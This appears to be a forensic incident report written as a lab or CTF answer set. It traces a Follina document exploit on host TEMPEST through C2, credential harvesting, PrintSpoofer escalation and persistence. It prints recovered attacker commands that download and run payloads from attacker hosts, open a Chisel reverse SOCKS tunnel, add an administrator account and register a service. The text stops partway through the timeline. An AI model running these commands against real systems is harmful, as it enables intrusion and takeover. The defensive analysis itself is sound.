# Incident Investigation Report
## Project Tempest — Full Forensic Analysis

---

| Field                | Details                                           |
|----------------------|---------------------------------------------------|
| **Report Title**     | Tempest – Endpoint Compromise & Full Machine Takeover |
| **Incident ID**      | TEMPEST-2022-001                                  |
| **Report Date**      | November 2026                                     |
| **Investigator**     | Viet Tai                                          |
| **Classification**   | Confidential – Internal Use Only                  |
| **Platform**         | Virtual Environment                               |
| **Victim Host**      | TEMPEST (`TEMPEST\benimaru`)                      |
| **CVE Referenced**   | CVE-2022-30190 (Follina)                          |

---

## Table of Contents

1. [Executive Summary](#1-executive-summary)
2. [Environment & Tools](#2-environment--tools)
3. [Investigation Methodology](#3-investigation-methodology)
4. [Findings & Evidence](#4-findings--evidence)
   - 4.1 [Preparation — Artefact Parsing & Integrity Verification](#41-preparation--artefact-parsing--integrity-verification)
   - 4.2 [Initial Access — Malicious Document](#42-initial-access--malicious-document)
   - 4.3 [Initial Access — Stage 2 Payload Execution](#43-initial-access--stage-2-payload-execution)
   - 4.4 [Initial Access — Malicious Document Traffic (Network)](#44-initial-access--malicious-document-traffic-network)
   - 4.5 [Discovery — Internal Reconnaissance](#45-discovery--internal-reconnaissance)
   - 4.6 [Privilege Escalation](#46-privilege-escalation)
   - 4.7 [Actions on Objective — Full Machine Takeover](#47-actions-on-objective--full-machine-takeover)
5. [Attack Timeline](#5-attack-timeline)
6. [MITRE ATT&CK Mapping](#6-mitre-attck-mapping)
7. [Indicators of Compromise (IOCs)](#7-indicators-of-compromise-iocs)
8. [Impact Assessment](#8-impact-assessment)
9. [Recommended Response](#9-recommended-response)
10. [Lessons Learned](#10-lessons-learned)

---

## 1. Executive Summary

A user on the **TEMPEST** workstation (`TEMPEST\benimaru`) was compromised following the download and opening of a weaponised Microsoft Word document (`free_magicules.doc`) from the domain `phishteam[.]xyz`. The document exploited **CVE-2022-30190 (Follina)**, a critical zero-click remote code execution vulnerability in the Microsoft Support Diagnostic Tool (`msdt.exe`), to silently execute a malicious PowerShell payload without requiring macros or additional user interaction beyond opening the file.

The attacker orchestrated a multi-stage attack chain: the initial payload dropped a ZIP archive into the Windows Startup folder to establish persistence, then executed a secondary binary (`first.exe`) compiled in the **Nim** programming language that established a command-and-control (C2) channel over HTTP (port 80) to `resolvecyber[.]xyz`. All C2 traffic was **Base64-encoded** to evade basic content inspection.

Through the C2 channel, the attacker performed internal reconnaissance, discovered hardcoded credentials in a PowerShell script (`automation.ps1`), and leveraged those credentials with **Windows Remote Management (WinRM)** to authenticate as a higher-privilege context. The attacker then deployed **PrintSpoofer** (`spf.exe`) to abuse **`SeImpersonatePrivilege`** and elevate to `NT AUTHORITY\SYSTEM`. With full system access, two new local user accounts (`shion`, `shuna`) were created, and a Windows service (`TempestUpdate2`) was registered as a final persistence mechanism to survive reboots.

**Conclusion:** The machine `TEMPEST` was fully compromised. The attacker maintained persistent, privileged access and established multiple redundant footholds. Immediate containment, eradication, and a full system rebuild are recommended.

---

## 2. Environment & Tools

### 2.1 Incident Environment

| Item              | Details                                             |
|-------------------|-----------------------------------------------------|
| **Hostname**      | TEMPEST                                             |
| **Victim User**   | `TEMPEST\benimaru`                                  |
| **OS**            | Windows (Virtual Machine)                           |
| **Investigation** | Offline log analysis (no live system access)        |

### 2.2 Artefacts Provided

| Artefact         | Description                                                      |
|------------------|------------------------------------------------------------------|
| `sysmon.evtx`    | Sysmon event log — process creation, network events, file events |
| `windows.evtx`   | Windows Security log — authentication & account management       |
| `sysmon.csv`     | CSV conversion of Sysmon logs for Timeline Explorer              |
| `windows.csv`    | CSV conversion of Windows Security logs for Timeline Explorer    |
| `capture.pcapng` | Full network packet capture of attacker traffic                  |

### 2.3 Tools Used

#### Endpoint Log Analysis

| Tool                  | Purpose                                                                                   |
|-----------------------|-------------------------------------------------------------------------------------------|
| **EvtxECmd**          | Command-line tool that parses `.evtx` Windows Event Log files into CSV, JSON, or XML      |
| **Timeline Explorer** | GUI-based data filtering and navigation tool for structured CSV log datasets              |
| **SysmonView**        | Visualises Sysmon logs in a graphical format (requires XML export via Event Viewer)       |
| **Event Viewer**      | Native Windows tool for browsing and filtering `.evtx` event logs offline                 |

#### Network Traffic Analysis

| Tool          | Purpose                                                                                    |
|---------------|--------------------------------------------------------------------------------------------|
| **Wireshark** | Deep packet inspection and protocol-level analysis of `capture.pcapng`                     |
| **Brim**      | High-performance log search and C2 traffic analysis using Zeek-style query language        |

#### Threat Intelligence & Utilities

| Tool           | Purpose                                                                   |
|----------------|---------------------------------------------------------------------------|
| **VirusTotal** | Hash reputation lookup and malware family identification                  |
| **CyberChef**  | Decoding Base64-encoded payloads extracted from C2 traffic and event logs |

---

## 3. Investigation Methodology

This investigation followed a structured, hypothesis-driven approach aligned with the **PICERL** incident response lifecycle:

1. **Preparation** — Parsed raw `.evtx` artefacts into CSV format using **EvtxECmd** for use in Timeline Explorer. Verified the integrity of all artefacts by computing their **SHA256** hash values using PowerShell's built-in `Get-FileHash` cmdlet. Exported Sysmon logs to XML for use in SysmonView.

2. **Identification** — Correlated initial alert intel (`.doc` extension, Chrome download) with Sysmon **Event ID 15** (FileCreateStreamHash) to identify the malicious document. Used Event IDs strategically throughout the investigation:
   - **EID 1** — Process Creation (tracking process chains and malicious execution)
   - **EID 3** — Network Connection (tracing C2 IP addresses and ports)
   - **EID 11** — File Create (payload drop locations)
   - **EID 15** — FileCreateStreamHash (ADS/Zone.Identifier — Internet-downloaded files)
   - **EID 22** — DNS Query (malicious domain resolution)
   - **EID 4720** — New User Account Created (Windows Security Log)
   - **EID 4732** — Member Added to Security-Enabled Local Group

3. **Containment (Simulated)** — Identified and documented all attacker-controlled infrastructure, persistence mechanisms, and created accounts.

4. **Eradication (Recommended)** — Documented all IOCs and recommended remediation steps.

5. **Recovery (Recommended)** — Outlined steps to restore the system to a known-good state.

6. **Lessons Learned** — Identified detection opportunities and security control gaps.

> **Note:** All CyberChef decoding was performed against Base64-encoded strings extracted from both Sysmon logs and network captures (Brim query results). Decoded payloads were analysed to reconstruct the attacker's exact command sequences in chronological order.

---

## 4. Findings & Evidence

### 4.1 Preparation — Artefact Parsing & Integrity Verification

Before beginning the investigation, all log artefacts were parsed and prepared for analysis.

**EvtxECmd — Converting EVTX to CSV:**

The following PowerShell command was used to convert `sysmon.evtx` and `windows.evtx` into CSV format for ingestion into Timeline Explorer:

```powershell
.\EvtxEcmd.exe -f 'C:\Users\user\Desktop\Incident Files\sysmon.evtx' --csv 'C:\Users\user\Desktop\Incident Files' --csvf sysmon.csv
```

**Command breakdown:**
- `.\EvtxEcmd.exe` — Executes EvtxECmd from the current directory.
- `-f '<path>'` — Specifies the target `.evtx` file to parse.
- `--csv '<directory>'` — Sets the output format to CSV and specifies the destination directory.
- `--csvf sysmon.csv` — Sets an explicit output filename (without this flag, the tool generates a timestamped filename).

The same command structure was applied for `windows.evtx`.

**Artefact Integrity — SHA256 Hash Verification:**

Before analysis, the SHA256 hash of each artefact was computed using PowerShell to establish a forensic chain of custody:

```powershell
Get-FileHash -Algorithm SHA256 '<file_path>'
```

**Command breakdown:**
- `Get-FileHash` — Built-in PowerShell cmdlet for computing file hash values.
- `-Algorithm SHA256` — Specifies the SHA256 (256-bit) hashing algorithm.
- `'<file_path>'` — The absolute path to the file being hashed.

The hash values of `capture.pcapng`, `windows.evtx`, and `sysmon.evtx` were recorded prior to any analysis to ensure artefact integrity was maintained.

> 📁 **Evidence:** `Evidence/01_preparation/` — Screenshots of EvtxECmd execution and Get-FileHash output.

---

### 4.2 Initial Access — Malicious Document

#### Q1 — Identifying the Malicious Document

**Hypothesis:** Since the analyst confirmed the user downloaded a `.doc` file via `chrome.exe`, Sysmon **Event ID 15** (FileCreateStreamHash) was the most relevant starting point. This event logs the creation of an **Alternate Data Stream (ADS)**, specifically `Zone.Identifier`, which Windows automatically appends to files downloaded from the internet. A `ZoneId=3` value confirms the file originated from the internet.

**Method:** Filtered Event ID 15 in Event Viewer within `sysmon.evtx`. The total event count in the file is **2,559 events**; filtering to EID 15 reduced this to **6 events**, making it straightforward to identify the relevant entry.

**Finding:** A `Zone.Identifier` ADS entry was identified for a `.doc` file downloaded via `chrome.exe`. The entry confirmed:
- The file was downloaded from the internet (`ZoneId=3`).
- The download was performed by `chrome.exe`.
- The domain associated with the download: **`phishteam[.]xyz`**

The SHA256 hash of the document was submitted to **VirusTotal** for reputation lookup. As this is a virtual environment, the result is not reflective of real-world threat intelligence.

**Findings Summary:**
| Item                  | Value                        |
|-----------------------|------------------------------|
| Malicious Document    | `free_magicules.doc`         |
| Attacker Domain       | `phishteam[.]xyz`            |
| Victim User           | `TEMPEST\benimaru`           |
| Download Method       | `chrome.exe`                 |

> **Answer Q1:** `free_magicules.doc`

> 📁 **Evidence:** `Evidence/02_initial_access/` — Event ID 15 filter, Zone.Identifier entry, VirusTotal result.

---

#### Q2 — PID of the Microsoft Word Process

**Method:** Since WINWORD.exe would interact with the downloaded file's `Zone.Identifier` stream when opening it, it would also generate an EID 15 event. The relevant time range was identified as approximately **5:12 PM – 5:14 PM** based on surrounding evidence. Filtering EID 15 within this time window revealed the `WINWORD.exe` process entry.

**Finding:** The Microsoft Word process that opened the malicious document was identified with its Process ID.

| Item            | Value       |
|-----------------|-------------|
| Process Name    | WINWORD.exe |
| Process ID      | **496**     |
| Time (approx.)  | ~5:12 PM    |

> **Answer Q2:** `496`

> 📁 **Evidence:** `Evidence/02_initial_access/` — EID 15 showing WINWORD.exe and PID 496.

---

#### Q3 — IPv4 Address Resolved by the Malicious Domain

**Method:** Network-related Sysmon events were examined:
- **Event ID 3** (Network Connection) was filtered first but yielded no useful results.
- **Event ID 22** (DNS Query) was then filtered, focusing on the same suspicious time range. This produced the resolution record for `phishteam[.]xyz`.

**Finding:** The QueryResults field returned two IPv6 representations that both map to the same IPv4 address:

```
64:ff9b::a747:c7bf    →  NAT64-embedded IPv4 (prefix 64:ff9b)
::ffff:167.71.199.191 →  IPv4-mapped IPv6 address (prefix ::ffff)
```

**Decoding the NAT64 address:**
`a7 = 167`, `47 = 71`, `c7 = 199`, `bf = 191` → **167.71.199.191**

Both representations resolve to the same underlying IPv4 address.

| Item             | Value             |
|------------------|-------------------|
| Malicious Domain | `phishteam[.]xyz` |
| Resolved IP      | `167.71.199.191`  |

> **Answer Q3:** `167.71.199.191`

> 📁 **Evidence:** `Evidence/02_initial_access/` — EID 22 DNS query result with QueryResults field.

---

#### Q4 — Base64-Encoded Payload Executed by the Document

**Method:** When a malicious document exploits a vulnerability to execute code, the execution chain results in a new child process. **Event ID 1** (Process Creation) was filtered, focusing on entries where the `ParentProcessId` is **496** (WINWORD.exe) within the identified time range. Attention was paid to the `CommandLine` field, as Base64 payloads are characteristically long and visually distinct (often ending in `=` or `==`).

**Finding:** A child process `msdt.exe` was spawned by WINWORD.exe (PID 496). The CommandLine contained a lengthy Base64-encoded string. The working directory `C:\Users\benimaru\Downloads\` confirmed this was initiated from the malicious document's download location.

The Base64 string was decoded using **CyberChef**, revealing the following PowerShell command:

```powershell
$app=[Environment]::GetFolderPath('ApplicationData');
cd "$app\Microsoft\Windows\Start Menu\Programs\Startup";
iwr http://phishteam.xyz/02dcf07/update.zip -outfile update.zip;
Expand-Archive .\update.zip -DestinationPath ;
rm update.zip;
```

**Payload Analysis:**
- Navigates to the Windows **Startup folder** — any file placed here executes automatically at every user login.
- Downloads `update.zip` from the attacker's server (`phishteam[.]xyz`).
- Extracts the archive contents to the Startup folder.
- Deletes the ZIP file to remove evidence of the download.

This technique maps to **MITRE ATT&CK T1547.001 — Boot or Logon AutoStart Execution: Startup Folder**.

> **Answer Q4:** *(Base64 string as captured from EID 1 CommandLine)*

> 📁 **Evidence:** `Evidence/02_initial_access/` — EID 1 showing msdt.exe child of WINWORD (PID 496), CyberChef decode output.

---

#### Q5 — CVE Exploited for Remote Code Execution

**Method:** The execution chain — `WINWORD.exe` spawning `msdt.exe`, combined with a `.doc` file, a `.zip` payload, and a Startup folder persistence mechanism — is the hallmark indicator of **CVE-2022-30190**, also known as **"Follina"**. External research confirmed the vulnerability's signature.

**CVE-2022-30190 (Follina)** is a critical vulnerability in the **Microsoft Support Diagnostic Tool (MSDT)**. It allows arbitrary code execution when a specially crafted Office document calls MSDT via the `ms-msdt://` URI handler. No macros are required; simply opening the document triggers exploitation.

> **Answer Q5:** `CVE-2022-30190`

> 📁 **Evidence:** `Evidence/02_initial_access/` — Microsoft MSRC blog reference, process chain evidence.

---

### 4.3 Initial Access — Stage 2 Payload Execution

#### Q6 — Full Target Path of the Dropped Payload

**Method:** From the decoded PowerShell payload (Q4), the target directory was identified as the Windows Startup folder under the `ApplicationData` path. **Event ID 11** (FileCreate) was filtered to confirm the exact absolute path where the payload was written to disk.

**Finding:** The file creation event confirmed the full path where `update.zip` was extracted.

| Item         | Value                                                                            |
|--------------|----------------------------------------------------------------------------------|
| Payload Path | `C:\Users\benimaru\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup`|

> **Answer Q6:** `C:\Users\benimaru\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup`

> 📁 **Evidence:** `Evidence/03_stage2_execution/` — EID 11 FileCreate event confirming payload path.

---

#### Q7 — Command Executed Upon User Login

**Method:** Since the payload is located in the Startup folder, it executes when any user logs in. The parent process at login is `explorer.exe`. **Timeline Explorer** was used (filtering by `UserName`, `ParentCommandLine`) to identify the command triggered by the Startup folder payload.

**Finding:** Upon user login, the following command was automatically executed:

```powershell
C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -w hidden -noni certutil -urlcache -split -f 'http://phishteam.xyz/02dcf07/first.exe' C:\Users\Public\Downloads\first.exe; C:\Users\Public\Downloads\first.exe
```

**Command analysis:**
- `-w hidden` — Runs PowerShell in a hidden window (no user-visible console).
- `-noni` — Non-interactive mode (prevents prompts that could alert the user).
- `certutil -urlcache -split -f '<url>'` — Abuses the legitimate Windows `certutil.exe` utility to download the binary from the attacker's server and cache it locally.
- The downloaded binary `first.exe` is stored in `C:\Users\Public\Downloads\` and immediately executed.

| Item                   | Value                                              |
|------------------------|----------------------------------------------------|
| Executed By            | Startup folder payload (`update.zip` contents)     |
| Download Tool          | `certutil.exe` (Living off the Land Binary)        |
| Downloaded Binary      | `first.exe`                                        |
| Drop Location          | `C:\Users\Public\Downloads\first.exe`              |
| C2 Source              | `http://phishteam[.]xyz/02dcf07/first.exe`         |

> **Answer Q7:** `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -w hidden -noni certutil -urlcache -split -f 'http://phishteam.xyz/02dcf07/first.exe' C:\Users\Public\Downloads\first.exe; C:\Users\Public\Downloads\first.exe`

> 📁 **Evidence:** `Evidence/03_stage2_execution/` — Timeline Explorer filter result showing the full command.

---

#### Q8 — SHA256 Hash of the Stage 2 Binary

**Method:** Timeline Explorer was used again, filtering by `UserName` and `ParentProcess` (PowerShell), to locate the EID 1 entry for `first.exe` which includes its hash value.

| Item         | Value                                                              |
|--------------|--------------------------------------------------------------------|
| Binary Name  | `first.exe`                                                        |
| SHA256 Hash  | `CE278CA242AA2023A4FE04067B0A32FBD3CA1599746C160949868FFC7FC3D7D8` |

> **Answer Q8:** `CE278CA242AA2023A4FE04067B0A32FBD3CA1599746C160949868FFC7FC3D7D8`

> 📁 **Evidence:** `Evidence/03_stage2_execution/` — Timeline Explorer EID 1 entry for first.exe with hash.

---

#### Q9 — C2 Domain and Port Used by Stage 2 Binary

**Method:**
1. Filtered **Event ID 22** (DNS Query) in Event Viewer to identify the domain that `first.exe` attempted to connect to.
2. The resolved IP address was `167.71.222.162` (identified via NAT64/IPv4-mapped IPv6 notation, same as Q3).
3. Filtered **Event ID 3** (Network Connection) targeting `167.71.222.162` to determine the destination port.

| Item         | Value                   |
|--------------|-------------------------|
| C2 Domain    | `resolvecyber[.]xyz`    |
| C2 IP        | `167.71.222.162`        |
| C2 Port      | **80** (HTTP)           |

> **Answer Q9:** `resolvecyber.xyz:80`

> 📁 **Evidence:** `Evidence/03_stage2_execution/` — EID 22 DNS result, EID 3 network connection to port 80.

---

### 4.4 Initial Access — Malicious Document Traffic (Network)

**Summary of network-based findings at this stage:**
- Malicious download domain: `phishteam[.]xyz` → `167.71.199.191`
- C2 communication domain: `resolvecyber[.]xyz` → `167.71.222.162`
- Three malicious payloads identified: `free_magicules.doc`, `update.zip`, `first.exe`

#### Q10 — URL of the Malicious Payload Embedded in the Document

**Method:** Wireshark was used with the following display filter to isolate HTTP GET requests to the initial attacker-controlled server:

```
http.request.method == GET and ip.dst == 167.71.199.191
```

**Finding:** The filter revealed the URL that the malicious document called out to upon execution.

| Item        | Value                                            |
|-------------|--------------------------------------------------|
| Payload URL | `http://phishteam[.]xyz/02dcf07/index[.]html`   |

> **Answer Q10:** `http://phishteam[.]xyz/02dcf07/index[.]html`

> 📁 **Evidence:** `Evidence/04_malicious_traffic/` — Wireshark HTTP GET filter result.

---

#### Q11 — Encoding Used on the C2 Connection

**Method:** Applied the same Wireshark filter, substituting the C2 server IP (`167.71.222.162`) to examine traffic from `first.exe` to its C2:

```
http.request.method == GET and ip.dst == 167.71.222.162
```

**Finding:** The HTTP GET requests contained heavily obfuscated query parameters. A sample encoded string was extracted and decoded using **CyberChef**, confirming the encoding scheme.

**Additional intelligence gathered from C2 traffic:**
- The C2 binary connects to a specific URL path: `/9ab62b5`
- HTTP method: `GET`
- **User-Agent header** revealed the binary was compiled using the **Nim** programming language — a notable indicator of the attacker's toolchain.

| Item                    | Value        |
|-------------------------|--------------|
| Encoding                | **Base64**   |
| C2 URL Path             | `/9ab62b5`   |
| Binary Language (UA)    | Nim          |

> **Answer Q11:** `Base64`

> 📁 **Evidence:** `Evidence/04_malicious_traffic/` — Wireshark C2 traffic, CyberChef decode confirmation.

---

### 4.5 Discovery — Internal Reconnaissance

The attacker, having established a stable C2 channel via `first.exe`, proceeded to use it as an interactive shell to enumerate the compromised machine. All commands were transmitted as Base64-encoded strings over HTTP GET requests to `resolvecyber[.]xyz:80`.

#### Q12 — Password Discovered in Sensitive File

**Method:** Brim was used to query and sort the C2 traffic chronologically. The following query was constructed to isolate relevant HTTP records:

```
_path="http" "resolvecyber[.]xyz" id.resp_p==80
| cut ts, host, id.resp_p, uri
| sort ts
```

**Query breakdown:**
- `_path="http"` — Filters to HTTP protocol logs only.
- `"resolvecyber[.]xyz"` — Matches records containing the C2 domain in any field (host, referrer, etc.).
- `id.resp_p==80` — Narrows to connections where the destination port is 80.
- `cut ts, host, id.resp_p, uri` — Displays only four relevant fields: timestamp, host, port, and URI.
- `sort ts` — Orders results chronologically (oldest to newest) to reconstruct the attack sequence.

Each URI contained a Base64-encoded query parameter (`q`). The encoded strings were decoded sequentially using **CyberChef**, in chronological order, to reconstruct the attacker's command sequence.

**Finding:** One of the decoded commands revealed the attacker had discovered and read the contents of a file named `automation.ps1`, which contained hardcoded credentials:

| Item                 | Value                |
|----------------------|----------------------|
| Sensitive File       | `automation.ps1`     |
| Harvested Password   | **`infernotempest`** |

> **Answer Q12:** `infernotempest`

> 📁 **Evidence:** `Evidence/05_discovery/` — Brim query results, CyberChef decode of automation.ps1 command.

---

#### Q13 — Listening Port for Remote Shell (WinRM)

**Method:** Continuing the sequential decoding of Base64-encoded C2 commands, the attacker executed a command to enumerate all listening ports on the compromised machine.

**Finding:** The decoded command output revealed port **5985** was listening. External research confirmed:
- **Port 5985** is the default port for **Windows Remote Management (WinRM)** over HTTP.
- This port allows remote PowerShell sessions and is commonly targeted for lateral movement when credentials are available.

| Item             | Value                                      |
|------------------|--------------------------------------------|
| Listening Port   | **5985**                                   |
| Service          | Windows Remote Management (WinRM) over HTTP|

> **Answer Q13 (Port):** `5985`

> 📁 **Evidence:** `Evidence/05_discovery/` — Brim decoded port enumeration command output.

---

#### Q14 (Reverse Proxy) — Command to Establish Reverse SOCKS Proxy

**Method:** Continuing the sequential CyberChef decoding, the final Base64-encoded command in the discovery phase revealed the attacker downloading another binary from `phishteam[.]xyz`. Investigation of the binary in **Timeline Explorer** (filtering by `ParentProcess`) revealed the full execution command for the reverse proxy.

**Finding:** The attacker downloaded and executed **Chisel** (`ch.exe`), a fast TCP tunnel tool commonly used for reverse SOCKS proxy setups in post-exploitation scenarios.

```
C:\Users\benimaru\Downloads\ch.exe client 167.71.199.191:8080 R:socks
```

**Command breakdown:**
- `ch.exe client` — Runs Chisel in client mode (connects outbound to the attacker's server).
- `167.71.199.191:8080` — The attacker's server IP and port where the Chisel server is listening.
- `R:socks` — Requests a reverse SOCKS proxy tunnel — allowing the attacker to route traffic through the compromised machine into the internal network.

**Chisel binary intelligence:**
| Item         | Value                                                              |
|--------------|--------------------------------------------------------------------|
| Binary Name  | `ch.exe`                                                           |
| SHA256       | `8A99353662CCAE117D2BB22EFD8C43D7169060450BE413AF763E8AD7522D2451` |
| VirusTotal   | Labelled as **Chisel** (open-source reverse proxy / tunnel tool)   |
| Drop Path    | `C:\Users\benimaru\Downloads\`                                     |

> **Answer Q14 (Proxy Command):** `C:\Users\benimaru\Downloads\ch.exe client 167.71.199.191:8080 R:socks`

> 📁 **Evidence:** `Evidence/05_discovery/` — Timeline Explorer result showing ch.exe execution, VirusTotal report.

---

#### Q15 (Auth Service) — Service Used to Authenticate with Harvested Credentials

**Method:** Timeline Explorer was used to filter events by `UserName` (`TEMPEST\benimaru`), Event ID 1, sorted by timestamp ascending. Immediately after the Chisel reverse proxy execution event, the next process in the chain was identified.

**Finding:** The process `wsmprovhost.exe` appeared immediately after the reverse proxy was established. Research confirmed this process is the **Windows Remote Management (WinRM)** provider host — it handles incoming WinRM connections. The attacker used the credentials harvested from `automation.ps1` (`infernotempest`) to authenticate via WinRM through the Chisel tunnel.

| Item              | Value                               |
|-------------------|-------------------------------------|
| Process           | `wsmprovhost.exe`                   |
| Service           | **Windows Remote Management (WinRM)**|
| Port              | 5985 (HTTP)                         |
| Credentials Used  | Harvested from `automation.ps1`     |

> **Answer Q15 (Service):** `WinRM`

> 📁 **Evidence:** `Evidence/05_discovery/` — Timeline Explorer showing wsmprovhost.exe following ch.exe.

---

### 4.6 Privilege Escalation — Exploiting SeImpersonatePrivilege

#### Q16 — Binary Used for Privilege Escalation

**Method:** With an authenticated WinRM session via `wsmprovhost.exe`, the attacker's next step was privilege escalation. Timeline Explorer was filtered by `ParentProcess` and Event ID 1, focusing on processes spawned from the WinRM context.

**Finding:** Two new malicious binaries were identified as downloaded and executed in this phase:
- `spf.exe` — the privilege escalation tool.
- `final.exe` — the new C2 implant to be used post-escalation.

| Item       | Value                                                              |
|------------|--------------------------------------------------------------------|
| Binary     | `spf.exe`                                                          |
| SHA256     | `8524FBC0D73E711E69D60C64F1F1B7BEF35C986705880643DD4D5E17779E586D` |

> **Answer Q16:** `spf.exe — 8524FBC0D73E711E69D60C64F1F1B7BEF35C986705880643DD4D5E17779E586D`

> 📁 **Evidence:** `Evidence/06_privilege_escalation/` — Timeline Explorer EID 1 showing spf.exe download.

---

#### Q17 — Tool Identified by Hash

**Method:** The SHA256 hash of `spf.exe` was submitted to **VirusTotal**.

**Finding:** VirusTotal identified the binary as **PrintSpoofer** — a well-known privilege escalation tool that abuses the Windows Print Spooler service to perform token impersonation.

> **Answer Q17:** `PrintSpoofer`

> 📁 **Evidence:** `Evidence/06_privilege_escalation/` — VirusTotal result for spf.exe SHA256.

---

#### Q18 — Privilege Exploited by PrintSpoofer

**Method:** External research on PrintSpoofer's mechanism of exploitation.

**Finding:** PrintSpoofer exploits **`SeImpersonatePrivilege`** — a Windows privilege that, when held by a service account or user, allows that account to impersonate other users (including `NT AUTHORITY\SYSTEM`). PrintSpoofer abuses this by:
1. Creating a named pipe to which SYSTEM connects (triggered via the Print Spooler service).
2. Impersonating the SYSTEM-level token obtained from that connection.
3. Launching any specified executable under the impersonated SYSTEM context.

> **Answer Q18:** `SeImpersonatePrivilege`

> 📁 **Evidence:** `Evidence/06_privilege_escalation/` — Search information about printspoofer.

---

#### Q19 — Binary Used for C2 Under SYSTEM Context

**Method:** From the Timeline Explorer evidence in Q16, the full command executed by PrintSpoofer was identified.

**Finding:** The attacker executed `spf.exe` with the `-c` flag pointing to `final.exe`, causing PrintSpoofer to launch `final.exe` under `NT AUTHORITY\SYSTEM` privileges. `final.exe` subsequently established a new C2 connection to the attacker's infrastructure.

```
spf.exe -c final.exe
```

**Mechanism:**
1. The attacker's WinRM session user held `SeImpersonatePrivilege`.
2. PrintSpoofer abused this via Windows named-pipe impersonation and the Print Spooler service.
3. An impersonation token for `NT AUTHORITY\SYSTEM` was obtained.
4. `final.exe` was launched under SYSTEM context.
5. `final.exe` connected to the C2 server at `167.71.199.191:8080`.

> **Answer Q19:** `final.exe`

> 📁 **Evidence:** `Evidence/06_privilege_escalation/` — Timeline Explorer showing spf.exe -c final.exe command and final.exe C2 connection.

---

### 4.7 Actions on Objective — Full Machine Takeover

With `NT AUTHORITY\SYSTEM` access established via `final.exe`, the attacker proceeded to execute their primary objectives: creating persistent accounts and establishing a durable foothold.

#### Q20 — New Accounts Created

**Method:** Windows Security Log **Event ID 4720** (A user account was created) was filtered in Timeline Explorer (or Windows Event Log).

**Finding:** Two new local user accounts were created:

| Account | Action                              |
|---------|-------------------------------------|
| `shion` | Created; subsequently added to Administrators group |
| `shuna` | Created                             |

> **Answer Q20:** `shion`, `shuna`

> 📁 **Evidence:** `Evidence/07_actions_on_objective/` — EID 4720 events for shion and shuna.

---

#### Q21 — Missing Option in Failed Account Creation Attempts

**Method:** Brim was used to filter and retrieve all Base64-encoded commands sent over the second C2 channel (port 8080, `final.exe`). The commands were decoded chronologically using CyberChef to reconstruct the sequence of failed account creation attempts before the attacker succeeded.

**Finding:** The attacker's initial attempts to create accounts failed because a required option was omitted from the `net user` command. When the missing option was appended, the command succeeded.

**Comparison:**
- **Failed:** `net user shion <password>` — Without `/add`, this command attempts to modify an existing account rather than create a new one, resulting in an error.
- **Succeeded:** `net user shion <password> /add` — The `/add` flag explicitly creates a new account.

This was corroborated by Windows Security Log evidence showing one or more failed account creation events before EID 4720 success events.

> **Answer Q21:** `/add`

> 📁 **Evidence:** `Evidence/07_actions_on_objective/` — CyberChef decode of failed net user commands, comparison evidence.

---

#### Q22 — Command to Add Account to Administrators Group

**Method:** Continuing the sequential CyberChef decode of the C2 command stream.

**Finding:** The attacker executed the following command to grant `shion` local administrator privileges:

```cmd
net localgroup administrators /add shion
```

> **Answer Q22:** `net localgroup administrators /add shion`

> 📁 **Evidence:** `Evidence/07_actions_on_objective/` — CyberChef decode showing localgroup add command.

---

#### Q23 — Event ID for Addition to Sensitive Local Group

**Method:** Windows Security Log **Event ID 4732** (A member was added to a security-enabled local group) was filtered. Although the `MemberName` field appeared empty in the log, the `MemberSid` field was present. Cross-referencing the `MemberSid` from EID 4732 with the `SID` recorded in the EID 4720 event for `shion` confirmed they were equal, definitively identifying `shion` as the account added to the Administrators group.

> **Answer Q23:** `4732`

> 📁 **Evidence:** `Evidence/07_actions_on_objective/` — EID 4732 and EID 4720 side-by-side SID comparison.

---

#### Q24 — Persistence via Windows Service

**Method:** Filtering Timeline Explorer by user name `NT AUTHORITY\SYSTEM`, Event ID 1, focusing on `final.exe` as the initiating process, the attacker's service creation command was identified.

**Finding:** The attacker used the legitimate Windows `sc.exe` (Service Control Manager) utility to register a new persistent Windows service:

```cmd
C:\Windows\system32\sc.exe \\TEMPEST create TempestUpdate2 binpath= C:\ProgramData\final.exe start= auto
```

**Command breakdown:**
- `C:\Windows\system32\sc.exe` — The legitimate Windows Service Control Manager utility. Using the full path ensures the authentic built-in tool is invoked.
- `\\TEMPEST` — Targets the local machine by its hostname.
- `create` — Registers a new Windows service.
- `TempestUpdate2` — The internal name assigned to the new service (deliberately named to blend in as a legitimate update service).
- `binpath= C:\ProgramData\final.exe` — Specifies `final.exe` (the SYSTEM-level C2 implant) as the service executable.
- `start= auto` — Configures the service to start **automatically at boot**, before any user logs in — ensuring the C2 implant survives reboots and maintains access even without a user session.

This maps to **MITRE ATT&CK T1543.003 — Create or Modify System Process: Windows Service**.

> **Answer Q24:** `C:\Windows\system32\sc.exe \\TEMPEST create TempestUpdate2 binpath= C:\ProgramData\final.exe start= auto`

> 📁 **Evidence:** `Evidence/07_actions_on_objective/` — Timeline Explorer result showing sc.exe service creation command.

---

## 5. Attack Timeline

```
[~5:12 PM]  User benimaru downloads free_magicules.doc via Chrome from phishteam[.]xyz
            └─ Sysmon EID 15 (Zone.Identifier ADS, ZoneId=3)

[~5:12 PM]  User opens the document with WINWORD.exe (PID 496)
            └─ Sysmon EID 15 (WINWORD.exe interacts with ADS)

[~5:13 PM]  WINWORD.exe spawns msdt.exe via CVE-2022-30190 (Follina)
            └─ Sysmon EID 1 (ParentProcessId=496, Child=msdt.exe)
            └─ Base64-encoded PowerShell payload embedded in CommandLine

[~5:13 PM]  Payload decoded: PowerShell downloads update.zip from phishteam[.]xyz/02dcf07/
            └─ update.zip extracted to Startup folder for persistence (T1547.001)
            └─ update.zip deleted to cover tracks

[~5:14 PM] Startup folder payload executes upon next user login
            └─ Hidden PowerShell uses certutil to download first.exe
            └─ first.exe stored at C:\Users\Public\Downloads\first.exe
            └─ first.exe immediately executed

[~5:15 PM] first.exe establishes C2 channel
            └─ C2: resolvecyber[.]xyz → 167.71.222.162:80 (HTTP)
            └─ All commands transmitted as Base64-encoded GET parameters (/9ab62b5)
            └─ Binary compiled in Nim (identified via User-Agent)

[~5:16 PM]  Attacker uses C2 to enumerate machine
            └─ Discovers automation.ps1 containing password: infernotempest
            └─ Enumerates listening ports → finds WinRM on port 5985

[~5:17 PM] Attacker downloads ch.exe (Chisel) from phishteam[.]xyz
            └─ Executes: ch.exe client 167.71.199.191:8080 R:socks
